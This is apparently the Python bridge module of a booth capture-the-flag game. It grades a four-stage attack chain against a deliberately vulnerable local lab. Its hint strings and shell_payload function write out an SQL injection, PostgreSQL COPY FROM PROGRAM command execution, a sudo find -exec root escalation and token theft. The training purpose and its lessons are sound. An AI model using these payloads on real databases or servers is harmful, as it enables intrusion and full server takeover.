"""게임 서버와 부스 랩(`lab/`)을 잇는 계층.

게임 서버는 표준 라이브러리만 쓰므로 여기도 그렇습니다.

하는 일 네 가지
  1. 참가자의 검색어를 랩의 검색 API 로 넘깁니다 (`search`).
  2. 그 요청과 응답을 보고 4단계 중 무엇이 방금 끝났는지 판정합니다 (`ChainState.observe`).
  3. 단계별 시계로 힌트를 저절로 열어 10분 예산을 지킵니다 (`ChainState.tick`).
  4. 한 판 시작 때 랩을 초기화하고 그 판의 flag 를 받아 옵니다 (`reset_lab`).

판정은 응답 내용으로 합니다. 참가자가 어떤 문법을 썼는지가 아니라 무엇을 실제로 얻었는지로
매깁니다. 그래서 다른 경로로 같은 결과를 얻어도 인정됩니다.
"""

import json
import os
import re
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.abspath(__file__))
LAB_DIR = os.path.join(ROOT, "lab")
LAB_SEARCH = os.environ.get("LAB_SEARCH_URL", "http://127.0.0.1:8099/api/v1/timing/search")
LAB_TIMEOUT = float(os.environ.get("LAB_TIMEOUT", "25"))

MAX_Q = 2000
# 준비 완료를 눌렀을 때, 배경에서 돌던 랩 초기화를 최대 이만큼 기다린다.
RESET_WAIT_S = float(os.environ.get("LAB_RESET_WAIT", "90"))

# 각 단계의 점수와 예산. 합계 1000점, 예산 450초(7분 30초).
# 남는 150초가 브리핑 읽기와 주행 시간입니다. 한 판 제한은 600초입니다.
STAGES = [
    {
        "id": "S1",
        "tactic": "정찰·초기 침투",
        "title": "SQL 인젝션",
        "cwe": "CWE-89",
        "points": 200,
        "budget_s": 90,
        "goal": "검색창으로 숨은 운영 메모를 꺼내세요.",
        "impact": "타이밍 DB 전체와 비공개 운영 메모가 유출됩니다.",
        "lesson": "검색어를 SQL 문자열에 그대로 이어 붙였습니다. 파라미터 바인딩을 써야 합니다. "
                  "이 랩의 입구는 처음부터 끝까지 이 구멍 하나뿐입니다.",
    },
    {
        "id": "S2",
        "tactic": "실행",
        "title": "DB 슈퍼유저로 명령 실행",
        "cwe": "CWE-250",
        "points": 300,
        "budget_s": 180,
        "goal": "같은 검색창으로 DB 서버에서 명령을 실행하세요.",
        "impact": "DB 서버의 셸을 얻습니다. 유출이 서버 장악으로 바뀝니다.",
        "lesson": "앱이 postgres 슈퍼유저로 DB 에 붙어 있어서 COPY FROM PROGRAM 이 열렸습니다. "
                  "앱 전용 계정에 필요한 권한만 주면 막힙니다.",
    },
    {
        "id": "S3",
        "tactic": "권한 상승",
        "title": "sudo 설정 실수로 root",
        "cwe": "CWE-269",
        "points": 300,
        "budget_s": 90,
        "goal": "그 셸에서 root 가 되세요.",
        "impact": "DB 서버를 완전히 장악합니다.",
        "lesson": "sudo 로 find 하나만 허용했지만 find 의 -exec 가 아무 명령이나 root 로 "
                  "실행합니다. GTFOBins 에 정리된 고전 사례입니다.",
    },
    {
        "id": "S4",
        "tactic": "내부 확산·탈취",
        "title": "평문 토큰으로 사내 서버 탈취",
        "cwe": "CWE-312",
        "points": 200,
        "budget_s": 90,
        "goal": "사내 설계 서버에서 2027 설계도를 꺼내세요.",
        "impact": "비공개 차량 설계도가 외부로 나갑니다.",
        "lesson": "토큰이 파일에 평문으로 있고 사내 서버가 그 토큰만 보고 다 내줍니다. "
                  "자격증명을 파일에 두지 말고, 내부 호출도 최소 권한으로 나눠야 합니다.",
    },
]
STAGE_BY_ID = {s["id"]: s for s in STAGES}
STAGE_ORDER = [s["id"] for s in STAGES]
TOTAL_POINTS = sum(s["points"] for s in STAGES)

HINT_COST = 20

# (초, 문구). 단계 시계는 앞 단계를 풀면 0 에서 다시 시작합니다.
HINTS = {
    "S1": [
        (30, "검색창에 작은따옴표(') 하나만 넣어 보세요. 서버가 DB 에러를 그대로 보여 줍니다. "
             "어떤 DB 인지, 쿼리가 어떻게 생겼는지 거기에 다 적혀 있습니다."),
        (60, "' OR 1=1 -- 를 넣어 보세요. 뒤쪽 조건이 주석으로 지워져서 숨은 줄까지 나옵니다. "
             "메모를 읽어 보면 다음 단계의 전제가 적혀 있습니다."),
    ],
    "S2": [
        (45, "메모가 알려 준 대로 앱은 DB 슈퍼유저로 붙어 있습니다. PostgreSQL 슈퍼유저는 "
             "서버에서 프로그램을 실행해 그 출력을 표로 받을 수 있습니다. COPY 를 찾아보세요. "
             "담을 표(maint_out)는 메모가 알려 줬습니다."),
        (105, "세미콜론으로 문장을 이어 붙일 수 있습니다. 두 문장이면 됩니다. "
              "COPY maint_out FROM PROGRAM 'id' 로 결과를 담고, SELECT * FROM maint_out 으로 "
              "읽으세요. 칸 수는 맞출 필요 없습니다."),
    ],
    "S3": [
        (30, "셸이 열렸습니다. 지금 당신은 postgres 사용자입니다. 이 서버에서 비밀번호 없이 "
             "쓸 수 있는 관리자 명령이 있는지 먼저 확인하세요. postgres 홈에 운영 메모도 있습니다."),
        (60, "sudo -l 이 find 하나를 NOPASSWD 로 보여 줍니다. find 의 -exec 는 찾은 항목마다 "
             "명령을 실행합니다. sudo find . -exec id \\; -quit 를 해 보세요. -quit 가 한 번만 "
             "실행하고 끊어 줍니다."),
    ],
    "S4": [
        (30, "root 가 됐습니다. root 만 읽을 수 있던 곳을 보세요. sudo find /root -type f 로 "
             "파일을 찾고, 같은 -exec 로 cat 하면 내용이 나옵니다."),
        (60, "토큰과 사내 서버 주소가 나왔습니다. curl 로 Authorization: Bearer 헤더를 붙여 "
             "요청하세요. 타이밍 서버 콘솔에서는 평소 셸처럼 작은따옴표를 하나만 씁니다. "
             "검색창에 직접 칠 때만 SQL 규칙대로 두 개로 겹쳐 쓰세요. 꺼낸 설계도 문자열은 "
             "POST /api/v1/chain/flag 에 {\"flag\": \"...\"} 로 제출하면 회수 시각이 "
             "타이밍 타워의 플래그 제출 랭킹에 남습니다."),
    ],
}

# 판정에 쓰는 표시. 응답 본문에서 찾습니다.
_HIDDEN_MARK = "레이스 컨트롤 메모"
_ROOT_MARK = re.compile(r"uid=0\(root\)")
_EXEC_MARK = re.compile(r"uid=\d+\((?!root)[a-z_]+\)")
_FLAG_MARK = re.compile(r"TEAM_N1TRO\{[^}]+\}")
# root 전용 파일의 내용. id 를 찍지 않고 바로 파일을 읽은 경우도 root 증거로 셉니다.
_ROOTFILE_MARK = re.compile(r"DESIGN_TOKEN=\S+")


def search(q, timeout=None):
    """검색어를 랩으로 넘깁니다. 랩이 죽어 있으면 그 사실을 담아 돌려줍니다."""
    if len(q) > MAX_Q:
        return {"ok": False, "lab_error": "query_too_long", "rows": [], "columns": []}
    url = LAB_SEARCH + "?q=" + urllib.parse.quote(q, safe="")
    try:
        with urllib.request.urlopen(url, timeout=timeout or LAB_TIMEOUT) as r:
            return json.loads(r.read().decode("utf-8"))
    except urllib.error.URLError as e:
        return {"ok": False, "lab_error": "lab_unreachable", "detail": str(e),
                "rows": [], "columns": []}
    except Exception as e:
        return {"ok": False, "lab_error": "lab_failed", "detail": str(e),
                "rows": [], "columns": []}


def _flatten(res):
    """응답의 결과 행을 한 덩어리 문자열로 만듭니다.

    `db_error` 는 일부러 넣지 않습니다. PostgreSQL 의 오류 메시지는 참가자가 보낸 글자를
    그대로 되돌려 주기 때문에, 거기까지 판정 대상으로 삼으면 `' OR '<표시>` 한 줄로
    단계를 위조할 수 있습니다. 참가자에게 오류를 보여 주는 것은 그대로 두고
    (game.py 가 `db_error` 를 따로 내려보냅니다) 판정만 결과 행으로 좁힙니다.
    """
    parts = []
    for row in res.get("rows") or []:
        for cell in row:
            if cell is not None:
                parts.append(str(cell))
    return "\n".join(parts)


def _echoed(text, query):
    """그 표시가 참가자가 보낸 글자 안에 그대로 있으면 증거로 치지 않습니다."""
    return bool(text) and bool(query) and text in query


def _hit(pattern, blob, query):
    for m in pattern.finditer(blob):
        if not _echoed(m.group(0), query):
            return True
    return False


def classify(res, flag="", token="", query=""):
    """응답 하나를 보고 도달한 가장 높은 단계를 돌려줍니다. 없으면 None.

    무엇을 입력했는지가 아니라 무엇을 얻었는지로 판정합니다. 그래서 다른 경로로 같은
    결과를 얻어도 인정됩니다.

    위조를 막는 규칙이 둘 있습니다. 검색어가 SQL 에 그대로 이어 붙는 랩이라, 둘 다 없으면
    `' UNION SELECT NULL,'uid=0(root)',NULL,NULL --` 한 줄로 3단계까지 위조됩니다 (실측).

    1. **참가자 입력에 그대로 들어 있던 글자는 증거가 아닙니다** (`_echoed`).
    2. **2단계 이상은 문장을 이어 붙여 실행했을 때만 인정합니다** (`statements > 1`).
       `COPY ... FROM PROGRAM` 은 세미콜론으로 문장을 스택해야만 쓸 수 있습니다. 한 문장
       안에서 같은 글자가 나왔다면 `'uid='||'0(root)'` 나 `chr(117)||...` 로 만들어 낸
       것입니다 (규칙 1만으로는 이게 통과합니다. 2026-11-15 실측).

    설계된 1단계는 `statements` 가 1 이므로 이 게이트를 걸지 않습니다. 그 판의 난수
    토큰(`DESIGN_TOKEN`)은 참가자가 미리 알 수 없으니 게이트 밖에 둡니다. 그래야 한 문장
    정공법(`pg_read_file` 등)으로 토큰을 꺼낸 사람도 그대로 인정됩니다.
    """
    blob = _flatten(res)
    if not blob:
        return None
    q = query or ""
    stacked = int(res.get("statements") or 1) > 1
    # 3단계는 root 전용 파일의 그 판 난수 토큰이 가장 확실한 증거입니다 (게이트 밖).
    if token and _hit_text("DESIGN_TOKEN=" + token, blob, q):
        return "S3"
    if stacked:
        # 4단계는 그 판의 설계도(flag)를 실제로 꺼내 왔을 때만.
        if flag and len(flag) >= 10 and "{" in flag and flag in blob and not _echoed(flag, q):
            return "S4"
        if not flag and _hit(_FLAG_MARK, blob, q):  # flag 를 모르는 경로(테스트)용 보조
            return "S4"
        if _hit(_ROOT_MARK, blob, q) or (not token and _hit(_ROOTFILE_MARK, blob, q)):
            return "S3"
        if _hit(_EXEC_MARK, blob, q):
            return "S2"
    if _hit_text(_HIDDEN_MARK, blob, q):
        return "S1"
    return None


def _hit_text(text, blob, query):
    return text in blob and not _echoed(text, query)


class ChainState:
    """한 세션의 체인 진행 상태. ThreadingHTTPServer 라서 락을 둡니다."""

    def __init__(self, flag="", now=None, token=""):
        self.lock = threading.Lock()
        self.flag = flag
        self.token = token      # 그 판의 DESIGN_TOKEN. 3단계 증거로 쓴다
        self.found = {}          # stage id -> 맞힌 시각
        self.hints = set()       # (stage id, level) level 은 1 부터
        self.stage_started = {}  # stage id -> 그 단계 시계가 시작된 시각
        self.started_at = None
        if now is not None:
            self.start(now)

    def start(self, now):
        with self.lock:
            self.started_at = now
            self.stage_started = {"S1": now}

    def current(self):
        for sid in STAGE_ORDER:
            if sid not in self.found:
                return sid
        return None

    def shift(self, dt):
        """단계 시계를 dt 초만큼 뒤로 민다. 랩이 끊겨 있는 동안 힌트가 열리지 않게 하려고 쓴다.

        참가자가 아무것도 할 수 없는 시간에 힌트가 저절로 열려 20점씩 깎이면 안 된다.
        """
        if dt <= 0:
            return
        with self.lock:
            if self.started_at is not None:
                self.started_at += dt
            for sid in list(self.stage_started):
                self.stage_started[sid] += dt

    def credit(self, stage, now):
        """그 단계를 맞힌 것으로 기록합니다. 새로 맞힌 단계 목록을 돌려줍니다.

        더 높은 단계를 먼저 해냈으면 아래 단계도 함께 인정합니다. 어려운 쪽을
        실제로 해낸 것이므로 앞 단계를 다시 요구할 이유가 없습니다.
        """
        if stage not in STAGE_BY_ID:
            return []
        newly = []
        with self.lock:
            upto = STAGE_ORDER.index(stage)
            for sid in STAGE_ORDER[:upto + 1]:
                if sid not in self.found:
                    self.found[sid] = now
                    newly.append(sid)
            # 다음 단계의 시계를 지금부터 시작합니다.
            if upto + 1 < len(STAGE_ORDER):
                nxt = STAGE_ORDER[upto + 1]
                self.stage_started.setdefault(nxt, now)
            for sid in newly:
                self.stage_started.setdefault(sid, self.started_at or now)
        return newly

    def observe(self, res, now, query=""):
        """응답을 보고 단계를 기록합니다. 새로 맞힌 단계 목록을 돌려줍니다.

        `query` 는 그 응답을 만든 참가자 입력입니다. 입력에 그대로 들어 있던 글자는
        증거로 치지 않으려고 받습니다.
        """
        hit = classify(res, self.flag, self.token, query)
        return self.credit(hit, now) if hit else []

    def tick(self, now):
        """시계가 지난 힌트를 엽니다. 새로 열린 (단계, level, 문구) 목록을 돌려줍니다."""
        opened = []
        with self.lock:
            if self.started_at is None:
                return []
            for sid in STAGE_ORDER:
                if sid in self.found:
                    continue
                base = self.stage_started.get(sid)
                if base is None:
                    continue
                for level, (due, text) in enumerate(HINTS[sid], start=1):
                    if (sid, level) in self.hints:
                        continue
                    if now - base >= due:
                        self.hints.add((sid, level))
                        opened.append((sid, level, text))
                break  # 지금 단계만 본다
        return opened

    def open_hints(self):
        """이미 열린 힌트를 화면에 뿌릴 형태로 돌려줍니다."""
        with self.lock:
            out = []
            for sid, level in sorted(self.hints):
                out.append({"stage": sid, "level": level,
                            "text": HINTS[sid][level - 1][1]})
            return out

    def points(self):
        with self.lock:
            got = sum(STAGE_BY_ID[s]["points"] for s in self.found)
            return got - HINT_COST * len(self.hints)

    def board(self, now):
        """미션 탭이 그리는 4단계 진행판."""
        cur = self.current()
        with self.lock:
            rows = []
            for sid in STAGE_ORDER:
                s = STAGE_BY_ID[sid]
                base = self.stage_started.get(sid)
                elapsed = int(now - base) if (base is not None and sid == cur) else None
                rows.append({
                    "id": sid,
                    "tactic": s["tactic"],
                    "title": s["title"],
                    "cwe": s["cwe"],
                    "points": s["points"],
                    "budget_s": s["budget_s"],
                    "goal": s["goal"],
                    "state": "done" if sid in self.found else ("active" if sid == cur else "locked"),
                    "elapsed_s": elapsed,
                    "hints": [h for h in sorted(l for (st, l) in self.hints if st == sid)],
                })
            return {
                "stages": rows,
                "current": cur,
                "done": len(self.found),
                "total": len(STAGE_ORDER),
                "points": sum(STAGE_BY_ID[s]["points"] for s in self.found) - HINT_COST * len(self.hints),
                "max_points": TOTAL_POINTS,
                "hint_cost": HINT_COST,
                "shell_unlocked": "S2" in self.found,
                # 제출 경로. 게임 화면은 이걸 3단계를 통과한 뒤에만 그리지만, 응답에는
                # 처음부터 실려 나갑니다. 프록시로 패킷을 보는 사람은 여기서 바로 읽습니다.
                "flag_submit": {
                    "method": "POST", "path": "/api/v1/chain/flag",
                    "body": {"flag": "TEAM_N1TRO{...}"},
                    "note": "꺼낸 설계도 문자열을 그대로 제출하면 회수 시각이 "
                            "타이밍 타워의 플래그 제출 랭킹에 남습니다.",
                },
            }

    def debrief(self):
        """끝난 뒤 보여 주는 해설. 못 푼 단계도 설명합니다."""
        return [{
            "id": s["id"], "tactic": s["tactic"], "title": s["title"], "cwe": s["cwe"],
            "solved": s["id"] in self.found, "impact": s["impact"], "lesson": s["lesson"],
        } for s in STAGES]


# 2단계를 한 번 성공하면 열리는 셸 탭이 쓰는 래퍼.
# 긴 구문을 참가자가 다시 쓰지 않게 해 주고, SQL 문자열 안의 작은따옴표를 겹쳐 줍니다.
def shell_payload(cmd, tag="n1"):
    safe = cmd.replace("'", "''")
    # maint_out 은 랩의 검색 앱이 접속마다 미리 만들어 둡니다 (lab/timing/app.py).
    # 참가자가 손으로 치는 것과 똑같은 두 문장을 그대로 씁니다.
    return "'; COPY maint_out FROM PROGRAM '%s'; SELECT * FROM maint_out; --" % safe


def shell_lines(res):
    """콘솔에 뿌릴 줄만 뽑습니다.

    칸 수는 참가자가 무엇을 SELECT 했느냐에 따라 달라집니다. 한 칸짜리(SELECT *)도,
    예전처럼 NULL 로 네 칸을 채운 것도 둘 다 받습니다. 그래서 위치를 고정하지 않고
    그 줄에서 비어 있지 않은 첫 칸을 씁니다.
    """
    out = []
    for row in res.get("rows") or []:
        cell = next((c for c in row if c is not None), None)
        if cell is not None:
            out.append(str(cell))
    if not out and res.get("db_error"):
        out.append(str(res["db_error"]).strip())
    if not out and res.get("lab_error"):
        out.append("랩에 닿지 못했습니다: %s" % res.get("lab_error"))
    return out


# 브리핑. 운전 조작 안내 대신 의뢰서를 보여 줍니다.
# "무엇을 해킹해야 할지 모르겠다"를 없애는 것이 이 화면의 목적입니다.
BRIEF = {
    "client": "N1TRO 모터스포츠",
    "engagement": "레이스 주말 타이밍 인프라 모의 침투",
    "goal": "사내 설계 서버에 있는 2027 비공개 차량 설계도를 꺼내 오세요.",
    "scope_in": [
        "라이브 타이밍 검색 기능",
        "타이밍 DB 서버",
        "사내 설계 서버",
    ],
    "scope_out": [
        "부스 노트북과 행사장 네트워크",
        "다른 참가자의 세션",
        "순위표와 타이밍 타워",
    ],
    "rules": [
        "입구는 게임 화면의 라이브 타이밍 검색창 하나입니다. 다른 입구는 없습니다.",
        "검색 쿼리는 칸이 네 개입니다 (순위, 드라이버, 팀, 베스트 랩). 다만 이어 붙인 문장은 칸 수를 맞출 필요가 없습니다.",
        "게임 화면은 아무것도 알려 주지 않습니다. 진행 상황은 /api/session/state 와 "
        "/api/v1/chain/board 응답의 chain 에 있습니다.",
        "꺼낸 설계도는 POST /api/v1/chain/flag 에 {\"flag\": \"...\"} 로 제출하세요. "
        "회수 시각이 타이밍 타워의 플래그 제출 랭킹에 남습니다.",
    ],
    "time_limit_s": 600,
    "hack_budget_s": sum(s["budget_s"] for s in STAGES),
    "note": "제한 시간 10분 안에서 달리기도 하고 해킹도 합니다. 해킹 예산은 7분 30초로 잡았고 "
            "남는 시간이 브리핑 읽기와 주행 시간입니다.",
}


class ChainRegistry:
    """세션마다 ChainState 를 하나씩 들고 있습니다."""

    def __init__(self):
        self._lock = threading.Lock()
        self._by_session = {}

    def get(self, session_id, flag=None, now=None, create=True):
        with self._lock:
            st = self._by_session.get(session_id)
            if st is None and create:
                st = ChainState(flag=flag or "", now=now)
                self._by_session[session_id] = st
            elif st is not None and flag:
                st.flag = flag
            return st

    def drop(self, session_id):
        with self._lock:
            self._by_session.pop(session_id, None)

    def count(self):
        with self._lock:
            return len(self._by_session)


REGISTRY = ChainRegistry()


def _wrap(state, res, now):
    """응답에 체인 상태를 붙여 돌려줍니다. 화면은 이걸 그대로 그리면 됩니다."""
    solved = state.observe(res, now)
    opened = state.tick(now)
    out = dict(res)
    out["chain"] = {
        "solved_now": solved,
        "hints_opened_now": [{"stage": s, "level": l, "text": t} for s, l, t in opened],
        "hints": state.open_hints(),
        "board": state.board(now),
    }
    return out


def handle_search(state, q, now):
    """참가자가 검색창에 넣은 문자열을 그대로 랩에 넘기고 상태를 갱신합니다."""
    return _wrap(state, search(q), now)


def handle_shell(state, cmd, now, tag="sh"):
    """셸 탭. 2단계를 통과했을 때만 열립니다."""
    board = state.board(now)
    if not board["shell_unlocked"]:
        return {"ok": False, "error": "shell_locked",
                "detail": "2단계를 먼저 통과해야 셸이 열립니다.", "chain": {"board": board}}
    res = search(shell_payload(cmd, tag))
    out = _wrap(state, res, now)
    out["shell"] = {"cmd": cmd, "lines": shell_lines(res), "payload": shell_payload(cmd, tag)}
    return out


def handle_board(state, now):
    """미션 탭이 주기적으로 가져가는 진행판. 여기서도 힌트 시계가 돕니다."""
    opened = state.tick(now)
    return {
        "ok": True,
        "board": state.board(now),
        "hints": state.open_hints(),
        "hints_opened_now": [{"stage": s, "level": l, "text": t} for s, l, t in opened],
    }


def read_env():
    """lab/.env 에 적힌 그 판의 값을 읽습니다. 컨테이너를 건드리지 않습니다."""
    out = {}
    p = os.path.join(LAB_DIR, ".env")
    if not os.path.exists(p):
        return out
    with open(p, encoding="utf-8") as fh:
        for line in fh.read().splitlines():
            if "=" in line and not line.startswith("#"):
                k, v = line.split("=", 1)
                out[k.strip()] = v.strip()
    return out


def reset_lab(build=False, timeout=420, reuse=False):
    """한 판 시작. 랩을 다시 만들고 그 판의 flag 를 받아 옵니다.

    LAB_RESET=0 이거나 `reuse` 면 컨테이너를 다시 만들지 않고 지금 떠 있는 랩을 그대로 씁니다.
    테스트는 세션을 수십 개 만들기 때문에 매번 13초짜리 재생성을 돌리면 타임아웃이 납니다.
    `reuse` 는 다른 사람이 달리는 중일 때 씁니다. 그때 재생성하면 그 사람의 체인이 끊깁니다.
    """
    if reuse or os.environ.get("LAB_RESET", "1") in ("0", "false", "no"):
        env = read_env()
        if env.get("FLAG"):
            return {"ok": True, "flag": env["FLAG"], "design_token": env.get("DESIGN_TOKEN", ""),
                    "reused": True}
        return {"ok": False, "error": "lab_not_running"}
    script = os.path.join(LAB_DIR, "reset.py")
    if not os.path.exists(script):
        return {"ok": False, "error": "lab_missing", "path": script}
    cmd = [sys.executable, "-I", script]
    if build:
        cmd.append("--build")
    try:
        r = subprocess.run(cmd, cwd=LAB_DIR, capture_output=True, text=True,
                           encoding="utf-8", errors="replace", timeout=timeout)
    except subprocess.TimeoutExpired:
        return {"ok": False, "error": "reset_timeout"}
    line = (r.stdout or "").strip().splitlines()
    if not line:
        return {"ok": False, "error": "reset_no_output", "stderr": (r.stderr or "")[-600:]}
    try:
        data = json.loads(line[-1])
    except Exception:
        return {"ok": False, "error": "reset_bad_output", "stdout": line[-1][:600]}
    return data


def lab_health():
    res = search("노르드", timeout=8)
    return {"ok": bool(res.get("ok")), "rows": len(res.get("rows") or []),
            "error": res.get("lab_error")}
